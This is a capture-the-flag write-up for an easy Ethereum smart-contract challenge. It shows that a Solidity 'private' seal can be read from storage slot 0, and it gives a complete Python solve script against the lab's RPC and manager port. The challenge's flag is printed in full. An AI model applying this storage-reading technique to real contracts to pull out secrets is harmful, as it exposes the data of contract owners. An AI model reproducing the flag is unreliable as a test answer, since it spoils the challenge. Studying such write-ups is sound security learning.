---
title: "ApprenticesEntryExam"
ctf: "MCTF 2026"
date: 2026-11-20
category: web
difficulty: easy
points: N/A
flag_format: "MCTF26{...}"
---

# ApprenticesEntryExam

## Finding the exam

`info` on the challenge manager handed me the `Setup` contract. `Setup` has a custom getter at
selector `0x24ef2db3` that returns the actual exam address. From there it was three questions and
a final `flag` command to the manager.

## Question I: the "private" seal

The seal is declared `private`, which sounds like it should be hidden. It isn't — `private` is
only a Solidity visibility keyword. The value is sitting in storage slot 0 and
`eth_getStorageAt(exam, 0)` returns it verbatim. That was the whole trick.

## Questions II and III, and the flag

I funded one fresh EOA with `fund <address> 1`, then called `breakSeal(seal)`, `payTuition()`
with exactly `0.042 ether`, and `signRegister(mark)` where `mark = uint256(uint160(msg.sender)) % 1000`.
Last step was `flag` to the manager. The RPC was `http://10.240.3.103:8545`, host `10.240.3.103`,
manager port 31337.

```python
import re, socket, time, requests
from web3 import Web3
from eth_account import Account
from Crypto.Hash import keccak

HOST, RPC = "10.240.3.103", "http://10.240.3.103:8545"
w3 = Web3(Web3.HTTPProvider(RPC))

def sel(sig):
    k = keccak.new(digest_bits=256); k.update(sig.encode())
    return "0x" + k.hexdigest()[:8]

def nc(cmd):
    s = socket.create_connection((HOST, 31337), timeout=8); s.settimeout(3)
    s.recv(4096)
    s.sendall((cmd + "\n").encode()); time.sleep(1.5)
    out = b""
    try:
        while True:
            d = s.recv(4096)
            if not d: break
            out += d
    except Exception:
        pass
    s.close()
    return out.decode(errors="replace")

# Setup address from the manager, then the exam address via Setup's getter
setup = w3.to_checksum_address(re.search(r"contract:\s*(0x[0-9a-fA-F]+)", nc("info")).group(1))
raw = w3.eth.call({"to": setup, "data": "0x24ef2db3"})
exam = w3.to_checksum_address("0x" + raw.hex()[-40:])

# Question I: private storage is public on-chain
seal = int.from_bytes(w3.eth.get_storage_at(exam, 0), "big")

# One-time faucet funding
acct = Account.create()
print(nc(f"fund {acct.address} 1"))
assert w3.eth.get_balance(acct.address) > 0

def send(data, value=0):
    tx = {
        "nonce": w3.eth.get_transaction_count(acct.address),
        "gasPrice": w3.eth.gas_price,
        "gas": 300000,
        "to": exam, "value": value, "data": data, "chainId": 31337,
    }
    signed = acct.sign_transaction(tx)
    receipt = w3.eth.wait_for_transaction_receipt(
        w3.eth.send_raw_transaction(signed.raw_transaction), timeout=30)
    assert receipt.status == 1

send(sel("breakSeal(uint256)") + seal.to_bytes(32, "big").hex())
send(sel("payTuition()"), w3.to_wei("0.042", "ether"))
mark = int(acct.address, 16) % 1000
send(sel("signRegister(uint256)") + mark.to_bytes(32, "big").hex())

print("passed:", w3.eth.call({"to": exam, "data": sel("passed()")}).hex()[-1])
print(nc("flag"))
```

Output (abridged):

```
passed: 1
| MCTF26{c9ngr4tz_0n_p4551ng_th3_f1r5t_3x4m} |
```

## Flag

```
MCTF26{c9ngr4tz_0n_p4551ng_th3_f1r5t_3x4m}
```

## What I took from it

- `private` in Solidity is not a secret; storage is readable with `eth_getStorageAt`.
- The selector `0x24ef2db3` on `Setup` was the pointer to the exam contract.
- The payment had to be exactly `0.042 ether`, and the register mark was just my address mod 1000.
